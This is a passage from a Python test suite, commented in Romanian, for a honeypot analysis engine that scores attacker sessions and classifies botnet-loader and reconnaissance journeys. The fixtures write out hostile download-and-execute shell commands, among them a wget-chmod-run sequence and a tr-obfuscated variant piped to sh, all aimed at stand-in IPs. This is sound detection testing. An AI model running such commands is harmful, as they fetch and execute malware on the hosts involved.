                f.write(bad)
            assert load_weights(out) is None, bad
        assert load_weights(os.path.join(folder, "lipseste.json")) is None
        with open(labeled, "w", encoding="utf-8") as f:
            f.write(json.dumps({"commands": ["id"], "label": ""}) + "\n")
        assert label_journeys.train_file(labeled, out) == 1

    start = datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)

    def run(ip, text, n, url=""):
        return full(event_type="command_exec", ip=ip, when=start + timedelta(seconds=n),
                    payload_details={"command": text, "extracted_url": url})
    # acelasi botnet de pe doua IP-uri (alt server) = un singur rand; intai cele unde vechiul si tipologia difera
    events = [run("203.0.113.1", "cd /tmp; wget http://198.51.100.1/x.arm7; chmod +x x.arm7; ./x.arm7", 1,
                  "http://198.51.100.1/x.arm7"),
              run("203.0.113.2", "cd /tmp; wget http://198.51.100.2/x.arm7; chmod +x x.arm7; ./x.arm7", 2,
                  "http://198.51.100.2/x.arm7"),
              run("203.0.113.3", "cd /tmp; $(echo vfds | tr a-y b-z) 198.51.100.9/x -O k; sh k", 3),
              full(ip="203.0.113.4", when=start)]
    rows = label_journeys.export_rows(events)
    assert [(row["ips"], row["type"], row["rules_severity"], row["typology_severity"]) for row in rows] == [
        (1, "botnet_loader", "NONE", "CRITICAL"), (2, "botnet_loader", "CRITICAL", "CRITICAL")]
    assert rows[1]["example_ips"] == ["203.0.113.1", "203.0.113.2"] and rows[0]["label"] == ""


def test_journey_in_profile_and_engine():
    import tune_thresholds
    from journey import summarize
    from texts import JOURNEY_TYPE_LABELS
    start = datetime.now(timezone.utc).replace(microsecond=0) - timedelta(hours=1)
    root = {"username": "root", "password": "root", "success": True}
    bot, curious, quiet = "203.0.113.7", "198.51.100.50", "192.0.2.9"
    events = [full(ip=bot, when=start, credentials=root),
              full(event_type="command_exec", ip=bot, when=start + timedelta(seconds=1),
                   payload_details={"command": "cd /tmp; wget http://198.51.100.1/x.arm7",
                                    "extracted_url": "http://198.51.100.1/x.arm7"}),
              full(event_type="command_exec", ip=bot, when=start + timedelta(seconds=2),
                   payload_details={"command": "./x.arm7 telnet"}),
              full(ip=curious, when=start, credentials=root),
              full(event_type="command_exec", ip=curious, when=start + timedelta(seconds=3),
                   payload_details={"command": "uname -a"}),
              full(ip=quiet, when=start, credentials=root)]
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    engine.ingest(events)
    profile = engine.attacker(bot)
    # descarca si ruleaza fara chmod: scorul pe sesiune ramane HIGH, parcursul il vede
    assert profile["session_severity"] == "HIGH"
    assert (profile["journey"]["type"], profile["journey"]["severity"], profile["journey"]["moves"]) == (
        "botnet_loader", "CRITICAL", ["get", "run"])
    view = present_stages(profile)["journey"]
    assert view["type_label"] == JOURNEY_TYPE_LABELS["botnet_loader"]
    assert view["move_labels"] == ["aduce o unealta", "o ruleaza"]
    assert present_stages(engine.attacker(quiet))["journey"] is None   # doar login, nicio comanda
    rows = engine.journeys()
    assert [row["ip"] for row in rows] == [bot, curious]
    spread = summarize(rows)
    assert spread["hybrid"]["CRITICAL"] == 1 and spread["typology"]["LOW"] == 1
    assert spread["types"] == {"botnet_loader": 1, "recon": 1}
    with tempfile.TemporaryDirectory() as folder:
        journal = os.path.join(folder, "received_events.jsonl")
        with open(journal, "w", encoding="utf-8") as f:
            for event in events:
                f.write(json.dumps(event) + "\n")
        result = tune_thresholds.analyze(tune_thresholds.read_journal(journal))
    assert result["journeys"]["hybrid"] == spread["hybrid"] and result["journeys"]["types"] == spread["types"]


if __name__ == "__main__":
    tests = [
        test_score_bands, test_command_words, test_id_is_a_whole_word, test_download_is_serious,
        test_mirai_probes, test_persistence_and_cleanup, test_http_rules, test_internal_ip,
        test_successful_login, test_brute_force_scales_with_attempts, test_session_stages,
        test_every_rule_has_a_recommendation, test_behavior_builds_the_profile_score,
        test_attacker_profile_counts_all_alerts, test_timestamp_must_fit_in_utc,
        test_brute_force_counting_is_fast_and_exact, test_obfuscated_log4shell, test_broken_request_line,
        test_stats_count_everything, test_correlation_recovers_a_botnet,
        test_attack_technique_tagging, test_clustering_groups_similar_behavior,
        test_blocklist_uses_all_alerts, test_nftables_handles_ipv6_and_empty,
        test_strongest_command_rule_wins, test_modern_command_variants,
        test_http_checks_user_agent_and_body, test_plus_is_a_space_in_urls, test_reader_skips_bad_lines,
        test_http_login_also_checks_the_path,
        test_command_injection_in_url, test_honeytoken_file_read, test_honeytoken_login_beats_brute_force,
        test_honeytoken_alerts_are_tagged, test_correlation_links_honeytoken_reader_and_user,
        test_session_keeps_usernames, test_honeytokens_match_the_agent, test_ready_for_the_database,
        test_no_saving_on_an_almost_full_disk, test_sqlite_storage, test_rebuild_from_journal, test_database_reads_match_a_simple_count,
        test_new_command_rules, test_hidden_commands_are_revealed, test_attacker_text_cannot_slow_us,
        test_php_cgi_exploit_and_tool_tags, test_honeypot_probe_logins, test_known_bots_are_tagged,
        test_tarpit_payload_is_checked, test_distributed_brute_force, test_session_speed_and_pace,
        test_script_fingerprint, test_same_subnet_link, test_incidents_group_alerts,
        test_known_scanners_are_benign, test_attacker_returns_after_long_pause, test_nodes_and_downloads,
        test_metrics_for_prometheus, test_every_new_rule_is_complete,
        test_persistence_needs_a_write, test_miners_and_new_accounts, test_variables_are_expanded,
        test_ipv6_zone_is_rejected, test_session_score, test_command_counts, test_one_command_many_rules,
        test_report_and_threshold_tuning, test_offline_reputation_lists,
        test_tool_checks_are_not_downloads, test_cowrie_import, test_journey_typology,
        test_journey_hybrid_and_training, test_journey_in_profile_and_engine,
    ]
    # un test scris, dar uitat in lista de mai sus, nu ruleaza nici in CI: verificam
    forgotten = [name for name, item in globals().items() if name.startswith("test_") and callable(item)
                 and item not in tests]
    assert not forgotten, f"teste care nu sunt in lista: {forgotten}"
    for test in tests:
        test()
        print(f"OK  {test.__name__}")
    print(f"\nToate cele {len(tests)} teste au trecut.")
